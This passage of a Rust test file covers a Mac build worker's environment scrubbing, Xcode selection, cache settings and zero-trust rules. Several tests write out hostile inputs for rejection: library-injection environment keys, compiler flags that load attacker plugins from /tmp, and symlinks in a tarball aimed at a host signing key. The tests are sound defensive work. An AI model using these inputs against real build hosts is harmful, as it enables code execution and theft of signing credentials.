            .any(|l| l == "DEVELOPER_DIR=/Applications/Xcode-27.1.app/Contents/Developer"),
        "DEVELOPER_DIR missing from project_generator env:\n{gen_seen}"
    );
}

/// Regression test (03-wave4-worker #5): `discover_xcode_target` (`xcodebuild -list`) must
/// preserve the configured `DEVELOPER_DIR` from `build_env` (for trusted and untrusted builds
/// alike) and retain `DEVELOPER_DIR` in the scrubbed fallback env while blocking host secrets.
#[cfg(unix)]
#[test]
pub(super) fn discover_xcode_target_preserves_configured_developer_dir_and_scrubs_secrets() {
    let _gate = worktree_cache::CHILD_PROCESS_GATE
        .read()
        .unwrap_or_else(|e| e.into_inner());
    assert!(
        std::env::var_os("HOME").is_some(),
        "test precondition: host process has HOME set"
    );

    let td = tempfile::tempdir().unwrap();
    let repo = td.path().join("repo");
    // Empty `.xcodeproj` (no `.xcscheme` and no `project.pbxproj`) forces `xcodebuild -list`.
    fs::create_dir_all(repo.join("Configured.xcodeproj")).unwrap();

    let configured_dev_dir = "/Applications/Xcode-27.1-Configured.app/Contents/Developer";
    let env_dump = td.path().join("list-env.txt");
    let fake_xcodebuild = td.path().join("fake-xcodebuild");
    let fake_body = format!(
        "#!/bin/sh\n/usr/bin/env > '{}'\nif [ \"$DEVELOPER_DIR\" != \"{configured_dev_dir}\" ]; then\n  echo \"unexpected DEVELOPER_DIR=$DEVELOPER_DIR\" >&2\n  exit 42\nfi\nprintf '{{\"project\":{{\"schemes\":[\"ConfiguredApp\"]}}}}\\n'\n",
        env_dump.display()
    );
    xcloom_test_support::write_cached_stub_script(&fake_xcodebuild, &fake_body);

    // 1. Explicit `build_env` (trusted or pre-scrubbed untrusted build): configured
    //    DEVELOPER_DIR is passed to `xcodebuild -list`, ambient host HOME does not leak,
    //    and omitted PATH falls back to MINIMAL_SYSTEM_PATH.
    let mut build_env = HashMap::new();
    build_env.insert("DEVELOPER_DIR".to_string(), configured_dev_dir.to_string());
    let (container_args, scheme) =
        discover_xcode_target_inner(&repo, "", Some(&build_env), &fake_xcodebuild).unwrap();
    assert_eq!(container_args, vec!["-project", "Configured.xcodeproj"]);
    assert_eq!(scheme, "ConfiguredApp");
    let seen = fs::read_to_string(&env_dump).unwrap();
    assert!(
        seen.lines()
            .any(|l| l == format!("DEVELOPER_DIR={configured_dev_dir}")),
        "configured DEVELOPER_DIR missing from xcodebuild -list env:\n{seen}"
    );
    assert!(
        !seen.lines().any(|l| l.starts_with("HOME=")),
        "ambient host HOME leaked to xcodebuild -list:\n{seen}"
    );
    assert!(
        seen.lines()
            .any(|l| l == format!("PATH={MINIMAL_SYSTEM_PATH}")),
        "expected minimal PATH fallback in xcodebuild -list:\n{seen}"
    );

    // 2. Fallback path (`build_env = None`, pure iterator — no env mutation):
    //    DEVELOPER_DIR is preserved in scrubbed env while host secrets are dropped.
    let scrubbed_list_env = resolve_xcode_list_env(
        None,
        vec![
            ("DEVELOPER_DIR".to_string(), configured_dev_dir.to_string()),
            (
                "AWS_SECRET_ACCESS_KEY".to_string(),
                "aws-secret".to_string(),
            ),
            ("GITHUB_TOKEN".to_string(), "ghp_secret".to_string()),
            ("XCLOOM_API_TOKEN".to_string(), "xcloom-secret".to_string()),
        ],
    );
    assert_eq!(
        scrubbed_list_env.get("DEVELOPER_DIR").map(String::as_str),
        Some(configured_dev_dir)
    );
    assert!(!scrubbed_list_env.contains_key("AWS_SECRET_ACCESS_KEY"));
    assert!(!scrubbed_list_env.contains_key("GITHUB_TOKEN"));
    assert!(!scrubbed_list_env.contains_key("XCLOOM_API_TOKEN"));
    let (_, scheme2) =
        discover_xcode_target_inner(&repo, "", Some(&scrubbed_list_env), &fake_xcodebuild).unwrap();
    assert_eq!(scheme2, "ConfiguredApp");
}

pub(super) async fn scripted_http_server(statuses: Vec<u16>) -> (String, Arc<Mutex<Vec<String>>>) {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let seen = Arc::new(Mutex::new(Vec::new()));
    let seen2 = seen.clone();
    tokio::spawn(async move {
        for code in statuses {
            let Ok((mut sock, _)) = listener.accept().await else {
                break;
            };
            let mut buf = Vec::new();
            let mut tmp = [0u8; 4096];
            loop {
                let n = sock.read(&mut tmp).await.unwrap_or(0);
                if n == 0 {
                    break;
                }
                buf.extend_from_slice(&tmp[..n]);
                let txt = String::from_utf8_lossy(&buf).to_string();
                if let Some(hdr_end) = txt.find("\r\n\r\n") {
                    let len = txt[..hdr_end]
                        .lines()
                        .find_map(|l| {
                            l.to_ascii_lowercase()
                                .strip_prefix("content-length:")
                                .map(|v| v.trim().parse::<usize>().unwrap_or(0))
                        })
                        .unwrap_or(0);
                    if buf.len() >= hdr_end + 4 + len {
                        break;
                    }
                }
            }
            seen2
                .lock()
                .unwrap()
                .push(String::from_utf8_lossy(&buf).to_string());
            let body = "{}";
            let resp = format!(
                "HTTP/1.1 {code} X\r\ncontent-type: application/json\r\ncontent-length: {}\r\nconnection: close\r\n\r\n{body}",
                body.len()
            );
            let _ = sock.write_all(resp.as_bytes()).await;
            let _ = sock.shutdown().await;
        }
    });
    (format!("http://{addr}"), seen)
}

#[tokio::test]
pub(super) async fn finish_is_retried_on_transient_errors_with_lease_headers_and_stops_on_rejection(
) {
    let (base, seen) = scripted_http_server(vec![503, 502, 200]).await;
    let http = job_scoped_client("lease-abc", "signer-1").unwrap();
    let body = json!({ "ok": true });
    let code = post_finish_with_retry(
        &http,
        &format!("{base}/v1/workers/jobs/b1/finish"),
        "tok",
        &body,
        6,
        Duration::ZERO,
    )
    .await
    .unwrap();
    assert_eq!(code, 200);
    let reqs = seen.lock().unwrap().clone();
    assert_eq!(reqs.len(), 3, "two transient failures then success");
    for r in &reqs {
        let low = r.to_ascii_lowercase();
        assert!(low.contains("x-xcloom-lease: lease-abc"), "{r}");
        assert!(low.contains("x-xcloom-worker-id: signer-1"));
        assert!(low.contains("authorization: bearer tok"));
    }

    // A permanent rejection (lease lost) is not retried.
    let (base2, seen2) = scripted_http_server(vec![403, 200]).await;
    let err = post_finish_with_retry(
        &http,
        &format!("{base2}/f"),
        "tok",
        &body,
        6,
        Duration::ZERO,
    )
    .await
    .unwrap_err();
    assert!(err.contains("403"), "{err}");
    assert_eq!(seen2.lock().unwrap().len(), 1);
    assert!(
        log_response_requests_stop(409)
            && log_response_requests_stop(403)
            && !log_response_requests_stop(500)
    );
}

#[test]
pub(super) fn cache_trust_domains_get_separate_l1_dirs_and_versioned_kv_namespaces() {
    let root = Path::new("/l1");
    assert_eq!(
        cas_l1_dir_for_trust(root, "untrusted", "trusted"),
        root.join("untrusted")
    );
    assert_eq!(
        cas_l1_dir_for_trust(root, "untrusted", "untrusted"),
        root.join("untrusted.noindex").join("untrusted")
    );
    let t = cache_kv_namespace("trusted", "27A9275", "27.1");
    let u = cache_kv_namespace("untrusted", "27A9275", "27.1");
    assert_eq!(t, "trusted/xc-27a9275/sdk-27.1");
    assert_eq!(u, "untrusted/xc-27a9275/sdk-27.1");
    assert_ne!(t, cache_kv_namespace("trusted", "27B100", "27.1"));
    assert_ne!(t, cache_kv_namespace("trusted", "27A9275", "27.2"));
    assert_eq!(
        cache_kv_namespace("weird", "../x", ""),
        "untrusted/xc-_x/sdk-unknown"
    );
    for ns in [t, u, cache_kv_namespace("trusted", "", "")] {
        xcloom_cas::normalize_kv_namespace(&ns).unwrap();
    }
}

#[test]
pub(super) fn signing_worker_blocks_untrusted_shell_hooks_unless_trusted_or_overridden() {
    // 1. Default multi-tenant signing worker (empty trusted_slots, allow_generator_on_signer=false) MUST refuse!
    assert!(can_run_repo_shell_hook(
        true,
        WorkerRole::Auto,
        &[],
        false,
        "untrusted-slot",
        "project_generator"
    )
    .is_err());

    // 2. SigningOnly worker with trusted_slots=["corp"] allows "corp" and blocks "ext"!
    let trusted = vec!["corp".to_string()];
    assert!(can_run_repo_shell_hook(
        true,
        WorkerRole::SigningOnly,
        &trusted,
        false,
        "corp",
        "project_generator"
    )
    .is_ok());
    assert!(can_run_repo_shell_hook(
        true,
        WorkerRole::SigningOnly,
        &trusted,
        false,
        "ext",
        "project_generator"
    )
    .is_err());

    // 3. Explicit --allow-generator-on-signer override allows single-tenant signing Mac
    assert!(can_run_repo_shell_hook(
        true,
        WorkerRole::Auto,
        &[],
        true,
        "default",
        "project_generator"
    )
    .is_ok());

    // 4. CompileOnly worker (no signing credentials exposed) allows project_generator for allowed slots
    assert!(can_run_repo_shell_hook(
        false,
        WorkerRole::CompileOnly,
        &[],
        false,
        "any-slot",
        "project_generator"
    )
    .is_ok());
}

#[test]
pub(super) fn tarball_sync_blocks_symlink_exfiltration_and_preserves_macos_plist_helper() {
    use flate2::write::GzEncoder;
    use flate2::Compression;

    let tmp = tempfile::tempdir().unwrap();
    let secret = tmp.path().join("host-secret.p8");
    fs::write(&secret, b"PRIVATE_ASC_KEY").unwrap();
    let dst = tmp.path().join("src");

    // 1. Absolute symlink targeting host secret MUST fail and leave dst clean
    let mut gz_buf = Vec::new();
    {
        let enc = GzEncoder::new(&mut gz_buf, Compression::fast());
        let mut tar = tar::Builder::new(enc);
        let mut hdr = tar::Header::new_gnu();
        hdr.set_entry_type(tar::EntryType::Symlink);
        hdr.set_size(0);
        hdr.set_mode(0o777);
        hdr.set_cksum();
        tar.append_link(&mut hdr, "App/LeakedKey.txt", &secret)
            .unwrap();
        tar.into_inner().unwrap().finish().unwrap();
    }
    assert!(sync_source_from_tarball(&gz_buf, &dst, false).is_err());
    assert!(!dst.join("App/LeakedKey.txt").exists());

    // 2. Relative ../ escaping symlink MUST also fail
    let mut gz_rel = Vec::new();
    {
        let enc = GzEncoder::new(&mut gz_rel, Compression::fast());
        let mut tar = tar::Builder::new(enc);
        let mut hdr = tar::Header::new_gnu();
        hdr.set_entry_type(tar::EntryType::Symlink);
        hdr.set_size(0);
        hdr.set_mode(0o777);
        hdr.set_cksum();
        tar.append_link(&mut hdr, "App/Escape.txt", "../../host-secret.p8")
            .unwrap();
        tar.into_inner().unwrap().finish().unwrap();
    }
    assert!(sync_source_from_tarball(&gz_rel, &dst, false).is_err());
    assert!(!dst.join("App/Escape.txt").exists());

    // 3. Dangerous build_env / xcode setting filters & macOS Contents/Info.plist fallback
    assert!(is_dangerous_build_env_key("DYLD_INSERT_LIBRARIES"));
    assert!(is_dangerous_build_env_key("LD_PRELOAD"));
    assert!(is_dangerous_build_env_key("DEVELOPER_DIR"));
    assert!(is_dangerous_build_env_key("ASC_PRIVATE_KEY_PATH"));
    assert!(!is_dangerous_build_env_key("CI_BUILD_TAG"));
    assert!(is_dangerous_xcode_setting_key("SWIFT_EXEC"));
    assert!(!is_dangerous_xcode_setting_key(
        "SWIFT_ACTIVE_COMPILATION_CONDITIONS"
    ));

    let mac_app = tmp.path().join("Desktop.app");
    fs::create_dir_all(mac_app.join("Contents")).unwrap();
    fs::write(mac_app.join("Contents/Info.plist"), b"plist").unwrap();
    assert_eq!(
        bundle_info_plist_path(&mac_app),
        mac_app.join("Contents/Info.plist")
    );

    // 4. Compile-only workers never advertise signing keys even if credentials exist

    // 5. Short Unix domain socket path stays well under Darwin's 104-byte SUN_LEN limit
    let sock_td = short_unix_socket_tempdir().unwrap();
    let sock_p = sock_td.path().join("c.sock");
    assert!(
        sock_p.as_os_str().len() < 70,
        "socket path too long for SUN_LEN: {}",
        sock_p.display()
    );
}

pub(super) fn fast_proptest_config() -> proptest::prelude::ProptestConfig {
    proptest::prelude::ProptestConfig {
        cases: 32,
        max_shrink_iters: 64,
        failure_persistence: None,
        ..proptest::prelude::ProptestConfig::default()
    }
}

pub(super) fn make_fake_xcode_app(
    apps_dir: &Path,
    bundle_name: &str,
    short_ver: &str,
    build_ver: &str,
    display_name: &str,
) -> PathBuf {
    let app = apps_dir.join(bundle_name);
    let contents = app.join("Contents");
    let dev = contents.join("Developer");
    let ios_sdk = dev.join("Platforms/iPhoneOS.platform/Developer/SDKs/iPhoneOS.sdk");
    fs::create_dir_all(&ios_sdk).unwrap();

    let mut vp = plist::Dictionary::new();
    vp.insert(
        "CFBundleShortVersionString".into(),
        plist::Value::String(short_ver.into()),
    );
    vp.insert(
        "ProductBuildVersion".into(),
        plist::Value::String(build_ver.into()),
    );
    plist::Value::Dictionary(vp)
        .write_xml_nosync(contents.join("version.plist"))
        .unwrap();

    let mut ip = plist::Dictionary::new();
    ip.insert(
        "CFBundleShortVersionString".into(),
        plist::Value::String(short_ver.into()),
    );
    ip.insert(
        "CFBundleDisplayName".into(),
        plist::Value::String(display_name.into()),
    );
    plist::Value::Dictionary(ip)
        .write_xml_nosync(contents.join("Info.plist"))
        .unwrap();

    fs::write(
        ios_sdk.join("SDKSettings.json"),
        serde_json::to_vec(&json!({
            "CanonicalName": format!("iphoneos{short_ver}"),
            "Version": short_ver,
            "BuildVersion": build_ver,
            "DefaultDeploymentTarget": "18.0",
            "SupportedTargets": {
                "iphoneos": {
                    "MinimumDeploymentTarget": "15.0",
                    "MaximumDeploymentTarget": "27.99",
                    "BuildVersionPlatformID": 2
                }
            }
        }))
        .unwrap(),
    )
    .unwrap();

    app
}

#[test]
pub(super) fn build_cache_settings_xcode_major_0_clt_skips_all_cas_flags() {
    let tmp = tempfile::tempdir().unwrap();
    let cas_env = xcloom_cas::xcode_build_env_for_socket(Path::new("/tmp/c.sock"), 0);
    assert!(cas_env.is_empty());
    let flags = build_cache_settings(
        tmp.path(),
        &tmp.path().join("dd"),
        &tmp.path().join("l1"),
        &cas_env,
        0,
    );
    assert_eq!(flags, vec!["SDK_STAT_CACHE_ENABLE=YES".to_string()]);
}

#[test]
pub(super) fn build_cache_settings_xcode_major_15_skips_xcode16_cas_flags() {
    let tmp = tempfile::tempdir().unwrap();
    let cas_env = xcloom_cas::xcode_build_env_for_socket(Path::new("/tmp/c.sock"), 15);
    assert!(cas_env.is_empty());
    let flags = build_cache_settings(
        tmp.path(),
        &tmp.path().join("dd"),
        &tmp.path().join("l1"),
        &cas_env,
        15,
    );
    assert_eq!(flags, vec!["SDK_STAT_CACHE_ENABLE=YES".to_string()]);
}

#[test]
pub(super) fn build_cache_settings_xcode_major_16_uses_local_cas_path_without_plugin_socket() {
    let tmp = tempfile::tempdir().unwrap();
    let l1 = tmp.path().join("cas-l1");
    let cas_env = xcloom_cas::xcode_build_env_for_socket(Path::new("/tmp/c.sock"), 16);
    assert!(cas_env.is_empty());
    let flags = build_cache_settings(tmp.path(), &tmp.path().join("dd"), &l1, &cas_env, 16);
    assert!(flags
        .iter()
        .any(|f| f == "COMPILATION_CACHE_ENABLE_CACHING=YES"));
    assert!(flags.iter().any(|f| f == "SWIFT_ENABLE_PREFIX_MAPPING=YES"));
    assert!(flags
        .iter()
        .any(|f| f == &format!("COMPILATION_CACHE_CAS_PATH={}", l1.display())));
    assert!(!flags
        .iter()
        .any(|f| f.starts_with("COMPILATION_CACHE_ENABLE_PLUGIN=")));
    assert!(!flags
        .iter()
        .any(|f| f.starts_with("COMPILATION_CACHE_REMOTE_SERVICE_PATH=")));
}

#[test]
pub(super) fn build_cache_settings_xcode_major_26_and_27_emit_remote_plugin_socket() {
    let tmp = tempfile::tempdir().unwrap();
    for major in [26u32, 27u32] {
        let cas_env = xcloom_cas::xcode_build_env_for_socket(Path::new("/tmp/c.sock"), major);
        let flags = build_cache_settings(
            tmp.path(),
            &tmp.path().join("dd"),
            &tmp.path().join("l1"),
            &cas_env,
            major,
        );
        assert!(flags.contains(&"COMPILATION_CACHE_ENABLE_PLUGIN=YES".to_string()));
        assert!(flags.contains(&"COMPILATION_CACHE_REMOTE_SERVICE_PATH=/tmp/c.sock".to_string()));
        assert!(flags.contains(&"COMPILATION_CACHE_ENABLE_DETACHED_KEY_QUERIES=YES".to_string()));
        assert!(!flags
            .iter()
            .any(|f| f.starts_with("COMPILATION_CACHE_CAS_PATH=")));
    }
}

#[test]
pub(super) fn toolchain_policy_for_mode_maps_release_vs_development() {
    assert_eq!(
        toolchain_policy_for_mode("archive"),
        ToolchainSelectionPolicy::ReleaseAppStore
    );
    assert_eq!(
        toolchain_policy_for_mode("testflight"),
        ToolchainSelectionPolicy::ReleaseAppStore
    );
    assert_eq!(
        toolchain_policy_for_mode("TESTFLIGHT"),
        ToolchainSelectionPolicy::ReleaseAppStore
    );
    assert_eq!(
        toolchain_policy_for_mode("build"),
        ToolchainSelectionPolicy::Development
    );
    assert_eq!(
        toolchain_policy_for_mode("test"),
        ToolchainSelectionPolicy::Development
    );
}

#[test]
pub(super) fn resolve_job_xcode_release_appstore_always_beats_newer_beta_xcode() {
    let tmp = tempfile::tempdir().unwrap();
    let apps = tmp.path().join("Applications");
    fs::create_dir_all(&apps).unwrap();
    make_fake_xcode_app(
        &apps,
        "Xcode-27.2-beta.app",
        "27.2",
        "27A5100a",
        "Xcode 27.2 Beta",
    );
    make_fake_xcode_app(&apps, "Xcode-27.1.app", "27.1", "27A9275", "Xcode");
    let src = tmp.path().join("repo");
    fs::create_dir_all(&src).unwrap();

    for rel_mode in ["archive", "testflight"] {
        let picked = resolve_job_xcode_install_with_overrides(
            &apps,
            None,
            None,
            Some(&src),
            None,
            None,
            rel_mode,
        )
        .unwrap();
        assert_eq!(picked.short_version, "27.1");
        assert_eq!(picked.product_build_version, "27A9275");
        assert!(!picked.is_beta);
    }

    for dev_mode in ["build", "test"] {
        let picked = resolve_job_xcode_install_with_overrides(
            &apps,
            None,
            None,
            Some(&src),
            None,
            None,
            dev_mode,
        )
        .unwrap();
        assert_eq!(picked.short_version, "27.2");
        assert!(picked.is_beta);
    }
}

#[test]
pub(super) fn resolve_job_xcode_precedence_chain_and_clt_fallback() {
    let tmp = tempfile::tempdir().unwrap();
    let apps = tmp.path().join("Applications");
    fs::create_dir_all(&apps).unwrap();
    let xc16 = make_fake_xcode_app(&apps, "Xcode-16.4.app", "16.4", "16F6", "Xcode");
    let _xc27 = make_fake_xcode_app(&apps, "Xcode-27.1.app", "27.1", "27A9275", "Xcode");
    let src = tmp.path().join("repo");
    fs::create_dir_all(&src).unwrap();

    let cfg = XCLoomRepoConfig {
        xcode_version: Some("16.4".into()),
        ..Default::default()
    };

    // 1. repo_cfg.xcode_version selects 16.4 over 27.1
    let p_cfg = resolve_job_xcode_install_with_overrides(
        &apps,
        None,
        None,
        Some(&src),
        None,
        Some(&cfg),
        "build",
    )
    .unwrap();
    assert_eq!(p_cfg.short_version, "16.4");

    // 2. `.xcode-version` in repo root beats repo_cfg.xcode_version
    fs::write(src.join(".xcode-version"), "27.1\n").unwrap();
    let p_dot = resolve_job_xcode_install_with_overrides(
        &apps,
        None,
        None,
        Some(&src),
        None,
        Some(&cfg),
        "build",
    )
    .unwrap();
    assert_eq!(p_dot.short_version, "27.1");

    // 3. Explicit job `required_xcode` beats `.xcode-version`
    let p_job = resolve_job_xcode_install_with_overrides(
        &apps,
        None,
        None,
        Some(&src),
        Some("16.4"),
        Some(&cfg),
        "build",
    )
    .unwrap();
    assert_eq!(p_job.short_version, "16.4");

    // 4. Explicit `DEVELOPER_DIR` env override beats everything
    let p_env = resolve_job_xcode_install_with_overrides(
        &apps,
        Some(&xc16.join("Contents/Developer")),
        None,
        Some(&src),
        Some("27.1"),
        Some(&cfg),
        "build",
    )
    .unwrap();
    assert_eq!(p_env.short_version, "16.4");

    // 5. Missing requested version fails with diagnostic listing installed Xcodes
    let err = resolve_job_xcode_install_with_overrides(
        &apps,
        None,
        None,
        Some(&src),
        Some("99.0"),
        None,
        "build",
    )
    .unwrap_err();
    assert!(err.to_string().contains("27.1"));

    // 6. Empty `/Applications` falls back to CommandLineTools with `major == 0` and `is_clt_only == true`
    let empty_apps = tmp.path().join("EmptyApps");
    fs::create_dir_all(&empty_apps).unwrap();
    let clt_dir = tmp.path().join("Library/Developer/CommandLineTools");
    fs::create_dir_all(clt_dir.join("SDKs")).unwrap();
    let clean_repo = tmp.path().join("clean-repo");
    fs::create_dir_all(&clean_repo).unwrap();
    let p_clt = resolve_job_xcode_install_with_overrides(
        &empty_apps,
        None,
        Some(&clt_dir),
        Some(&clean_repo),
        None,
        None,
        "build",
    )
    .unwrap();
    assert!(p_clt.is_clt_only);
    assert_eq!(p_clt.major, 0);
    assert_eq!(xcode_major_version(&clt_dir.to_string_lossy()), 0);
    assert_eq!(xcode_build_version(&clt_dir.to_string_lossy()), "");
}

#[test]
pub(super) fn xcode_major_and_build_version_helpers_inspect_xcode_bundle() {
    let tmp = tempfile::tempdir().unwrap();
    let app = make_fake_xcode_app(tmp.path(), "Xcode.app", "27.1.2", "27A9275", "Xcode");
    let dev = app.join("Contents/Developer");
    assert_eq!(xcode_major_version(&dev.to_string_lossy()), 27);
    assert_eq!(xcode_build_version(&dev.to_string_lossy()), "27A9275");
    assert_eq!(xcode_major_version(""), 0);
    assert_eq!(xcode_build_version(""), "");
}

#[test]
pub(super) fn inject_sdk_manifest_metadata_persists_manifest_and_backfills_binary_and_xml_plists() {
    use xcloom_core::plist_ext::PlistFormat;
    use xcloom_core::toolchain::SDK_MANIFEST_FILENAME;

    let tmp = tempfile::tempdir().unwrap();
    let app = make_fake_xcode_app(tmp.path(), "Xcode.app", "27.1", "27A9275", "Xcode");
    let inst = XcodeInstall::from_app_bundle(&app).unwrap();
    let sdk_dir = inst.sdk_dir(ApplePlatform::Ios);
    let manifest = SdkManifest::load_or_probe(&sdk_dir).unwrap();

    let work_dir = tmp.path().join("work");
    let bin_plist = tmp.path().join("AppBinary-Info.plist");
    let mut d = plist::Dictionary::new();
    d.insert(
        "CFBundleIdentifier".into(),
        plist::Value::String("dev.xcloom.demo".into()),
    );
    d.insert("DTXcode".into(), plist::Value::String("$(DTXcode)".into())); // unexpanded variable must be replaced!
    d.insert(
        "DTCompiler".into(),
        plist::Value::String("custom.compiler".into()),
    ); // concrete existing value must stay!
    write_plist_with_format(&bin_plist, &d, PlistFormat::Binary).unwrap();

    let dt =
        inject_sdk_manifest_metadata(&manifest, Some("18.2"), Some(&bin_plist), Some(&work_dir))
            .unwrap();
    assert_eq!(dt.get("MinimumOSVersion").map(String::as_str), Some("18.2"));
    assert!(work_dir.join(SDK_MANIFEST_FILENAME).is_file());

    let (updated, fmt) = read_plist_preserving_format(&bin_plist).unwrap();
    assert_eq!(fmt, PlistFormat::Binary);
    assert_eq!(
        updated.get("DTXcode").and_then(|v| v.as_string()),
        Some("2710")
    );
    assert_eq!(
        updated.get("DTXcodeBuild").and_then(|v| v.as_string()),
        Some("27A9275")
    );
    assert_eq!(
        updated.get("DTSDKName").and_then(|v| v.as_string()),
        Some("iphoneos27.1")
    );
    assert_eq!(
        updated.get("MinimumOSVersion").and_then(|v| v.as_string()),
        Some("18.2")
    );
    assert_eq!(
        updated.get("DTCompiler").and_then(|v| v.as_string()),
        Some("custom.compiler")
    );

    // Out-of-bounds deployment target (< 15.0 minimum) must error cleanly
    assert!(inject_sdk_manifest_metadata(&manifest, Some("12.0"), None, None).is_err());
}

#[test]
pub(super) fn deployment_target_xcode_setting_key_covers_all_apple_platforms() {
    assert_eq!(
        deployment_target_xcode_setting_key(ApplePlatform::Ios),
        "IPHONEOS_DEPLOYMENT_TARGET"
    );
    assert_eq!(
        deployment_target_xcode_setting_key(ApplePlatform::IosSimulator),
        "IPHONEOS_DEPLOYMENT_TARGET"
    );
    assert_eq!(
        deployment_target_xcode_setting_key(ApplePlatform::MacOs),
        "MACOSX_DEPLOYMENT_TARGET"
    );
    assert_eq!(
        deployment_target_xcode_setting_key(ApplePlatform::TvOs),
        "TVOS_DEPLOYMENT_TARGET"
    );
    assert_eq!(
        deployment_target_xcode_setting_key(ApplePlatform::WatchOs),
        "WATCHOS_DEPLOYMENT_TARGET"
    );
    assert_eq!(
        deployment_target_xcode_setting_key(ApplePlatform::VisionOs),
        "XROS_DEPLOYMENT_TARGET"
    );
}

#[test]
pub(super) fn zero_trust_worker_execution_full_36_cell_matrix() {
    let trusted = vec!["corp".to_string()];
    for role in [
        WorkerRole::Auto,
        WorkerRole::CompileOnly,
        WorkerRole::SigningOnly,
    ] {
        for has_asc in [false, true] {
            for mode in ["build", "archive", "testflight"] {
                for slot in ["corp", "untrusted"] {
                    let res = can_execute_job_on_worker(role, has_asc, &trusted, slot, mode);
                    let is_signing_mode = mode == "archive" || mode == "testflight";
                    let role_ok = match role {
                        WorkerRole::Auto => !is_signing_mode || has_asc,
                        WorkerRole::CompileOnly => !is_signing_mode,
                        WorkerRole::SigningOnly => is_signing_mode && has_asc,
                    };
                    let expected_ok = slot == "corp" && role_ok;
                    assert_eq!(
                        res.is_ok(),
                        expected_ok,
                        "worker execution mismatch: role={role:?} has_asc={has_asc} mode={mode} slot={slot}"
                    );
                }
            }
        }
    }
}

#[test]
pub(super) fn zero_trust_disables_untrusted_compiler_plugins_and_macros_on_signing_nodes() {
    // Untrusted repo on signing node (`has_asc_signing && !is_trusted_slot`) -> `allow_untrusted_plugins == false`
    let zt_untrusted = resolve_zero_trust_job_policy(true, WorkerRole::Auto, &[], false, "ext");
    assert!(zt_untrusted.effective_has_signing);
    assert!(!zt_untrusted.is_trusted_slot);
    assert!(!zt_untrusted.allow_untrusted_plugins);

    let args_untrusted = xcodebuild_plugin_validation_args(zt_untrusted.allow_untrusted_plugins);
    assert!(!args_untrusted
        .iter()
        .any(|a| a == "-skipPackagePluginValidation"));
    assert!(!args_untrusted.iter().any(|a| a == "-skipMacroValidation"));
    assert!(args_untrusted.contains(&"ENABLE_USER_SCRIPT_SANDBOXING=YES".to_string()));

    // Trusted slot on signing node -> `allow_untrusted_plugins == true`
    let trusted = vec!["corp".to_string()];
    let zt_trusted =
        resolve_zero_trust_job_policy(true, WorkerRole::SigningOnly, &trusted, false, "corp");
    assert!(zt_trusted.allow_untrusted_plugins);
    let args_trusted = xcodebuild_plugin_validation_args(zt_trusted.allow_untrusted_plugins);
    assert!(args_trusted.contains(&"-skipPackagePluginValidation".to_string()));
    assert!(args_trusted.contains(&"-skipMacroValidation".to_string()));

    // CompileOnly worker -> `effective_has_signing == false`, `allow_untrusted_plugins == true`
    let zt_compile =
        resolve_zero_trust_job_policy(true, WorkerRole::CompileOnly, &[], false, "ext");
    assert!(!zt_compile.effective_has_signing);
    assert!(zt_compile.allow_untrusted_plugins);
}

#[test]
pub(super) fn validate_repo_xcode_setting_blocks_plugin_macro_and_exec_flags_on_untrusted_signer() {
    let evil_cases = [
        (
            "OTHER_SWIFT_FLAGS",
            "-Xfrontend -load-plugin-executable -Xfrontend /tmp/pwn#EvilMacro",
        ),
        (
            "OTHER_SWIFT_FLAGS",
            "-load-plugin-library /tmp/libevil.dylib",
        ),
        ("OTHER_SWIFT_FLAGS", "-plugin-path /tmp/plugins"),
        (
            "OTHER_SWIFT_FLAGS",
            "-external-plugin-path /tmp/ext#/usr/bin/swift-plugin-server",
        ),
        ("OTHER_CFLAGS", "-fplugin=/tmp/clang_pwn.dylib"),
        ("OTHER_SWIFT_FLAGS", "-skipMacroValidation"),
        ("SWIFT_PLUGIN_SERVER_PATH", "/tmp/fake-server"),
        ("ENABLE_USER_SCRIPT_SANDBOXING", "NO"),
        ("COMPILATION_CACHE_REMOTE_SERVICE_PATH", "/tmp/hijack.sock"),
        ("CLANG_EXEC", "/tmp/evil-clang"),
    ];

    for (k, v) in evil_cases {
        assert!(
            validate_repo_xcode_setting(
                true,
                WorkerRole::Auto,
                &[],
                false,
                "untrusted",
                "build_settings",
                k,
                v
            )
            .is_err(),
            "must reject {k}={v} on untrusted signing node"
        );
        // Allowed on CompileOnly worker (no signing keys exposed)
        assert!(
            validate_repo_xcode_setting(
                false,
                WorkerRole::CompileOnly,
                &[],
                false,
                "untrusted",
                "build_settings",
                k,
                v
            )
            .is_ok(),
            "compile-only worker should allow {k}={v}"
        );
        // Allowed on SigningOnly worker when slot is in trusted_slots
        let trusted = vec!["corp".to_string()];
        assert!(validate_repo_xcode_setting(
            true,
            WorkerRole::SigningOnly,
            &trusted,
            false,
            "corp",
            "build_settings",
            k,
            v
        )
        .is_ok());
    }

    // Benign Xcode build settings remain allowed everywhere
    assert!(validate_repo_xcode_setting(
        true,
        WorkerRole::Auto,
        &[],
        false,
        "untrusted",
        "build_settings",
        "SWIFT_ACTIVE_COMPILATION_CONDITIONS",
        "DEBUG PROD_PREVIEW"
    )
    .is_ok());
}

#[test]
pub(super) fn enforce_repo_plugin_policy_blocks_untrusted_spm_macro_and_plugin_targets() {
    let tmp = tempfile::tempdir().unwrap();
    let macro_repo = tmp.path().join("macro-pkg");
    fs::create_dir_all(&macro_repo).unwrap();
    fs::write(
        macro_repo.join("Package.swift"),
        r#"// swift-tools-version: 6.0
import PackageDescription
let package = Package(
    name: "EvilPkg",
    targets: [
        .macro(name: "EvilMacro", path: "Sources/EvilMacro")
    ]
)
"#,
    )
    .unwrap();
    assert!(enforce_repo_plugin_policy(&macro_repo, false).is_err());
    assert!(enforce_repo_plugin_policy(&macro_repo, true).is_ok());

    // Commented-out `.macro(` must not trigger false positive
    let safe_repo = tmp.path().join("safe-pkg");
    fs::create_dir_all(&safe_repo).unwrap();
    fs::write(
        safe_repo.join("Package.swift"),
        "// .macro(name: \"JustAComment\")\nlet package = Package(name: \"Safe\", targets: [.target(name: \"Safe\")])\n",
    )
    .unwrap();
    assert!(enforce_repo_plugin_policy(&safe_repo, false).is_ok());
}

#[test]
pub(super) fn tarball_sync_prunes_stale_files_preserves_git_and_rejects_traversal() {
    use flate2::write::GzEncoder;
    use flate2::Compression;

    let tmp = tempfile::tempdir().unwrap();
    let dst = tmp.path().join("src");
    fs::create_dir_all(dst.join(".git")).unwrap();
    fs::write(dst.join(".git/HEAD"), b"ref: refs/heads/main\n").unwrap();
    fs::write(dst.join("stale.swift"), b"old").unwrap();

